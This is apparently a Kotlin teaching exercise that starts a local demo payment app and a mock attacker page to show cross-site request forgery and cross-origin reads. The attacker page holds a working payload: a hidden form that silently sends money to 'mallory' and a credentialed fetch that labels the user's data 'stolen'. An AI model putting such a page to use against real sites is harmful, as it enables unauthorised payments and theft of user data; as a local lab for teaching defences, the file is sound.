package ex10

import com.sun.net.httpserver.HttpExchange
import com.sun.net.httpserver.HttpServer
import java.net.InetSocketAddress
import java.net.URLDecoder

/** Starts two servers on your computer only. There is nothing to change in this file. */
fun main() {
    val app = WebApp()
    serve(8099) { exchange ->
        val form = exchange.requestBody.readBytes().decodeToString().split("&").filter { "=" in it }
            .associate { it.substringBefore("=") to URLDecoder.decode(it.substringAfter("="), Charsets.UTF_8) }
        val headers = exchange.requestHeaders.entries.associate { (name, values) -> name.lowercase() to values.joinToString("; ") }
        val reply = app.handle(Request(exchange.requestMethod, exchange.requestURI.path, headers, form))
        reply.headers.forEach { (name, value) -> exchange.responseHeaders.add(name, value) }
        reply.status to reply.body
    }
    serve(8098) { exchange ->
        exchange.responseHeaders.add("Content-Type", "text/html; charset=utf-8")
        200 to ATTACKER_PAGE
    }
    println("SplitSafe:           http://127.0.0.1:8099   (log in as ana / ana-demo)")
    println("The attacker's page: http://localhost:8098   (for the browser, another website)")
}

private fun serve(port: Int, handler: (HttpExchange) -> Pair<Int, String>) {
    val server = HttpServer.create(InetSocketAddress("127.0.0.1", port), 0)
    server.createContext("/") { exchange ->
        val (status, body) = handler(exchange)
        val bytes = body.toByteArray()
        exchange.sendResponseHeaders(status, if (bytes.isEmpty()) -1 else bytes.size.toLong())
        if (bytes.isNotEmpty()) exchange.responseBody.write(bytes)
        exchange.close()
    }
    server.start()
}

private val ATTACKER_PAGE = """
<!DOCTYPE html><title>Cat pictures</title>
<body style="font:18px system-ui;max-width:40rem;margin:3rem auto">
<h1>Cat pictures</h1>
<p>1. Read Ana's data with fetch: <b id="read">trying ...</b></p>
<p>2. <button id="pay">Show me a cat</button> (sends 45 euros to Mallory)</p>
<form id="f" action="http://127.0.0.1:8099/pay" method="POST" target="_blank" hidden>
  <input name="to" value="mallory"><input name="cents" value="4500">
</form>
<script>
  fetch("http://127.0.0.1:8099/api/me", { credentials: "include" })
    .then((r) => r.text()).then((t) => { read.textContent = "stolen: " + t; })
    .catch(() => { read.textContent = "blocked by the browser"; });
  pay.onclick = () => f.submit();
</script>
""".trim()
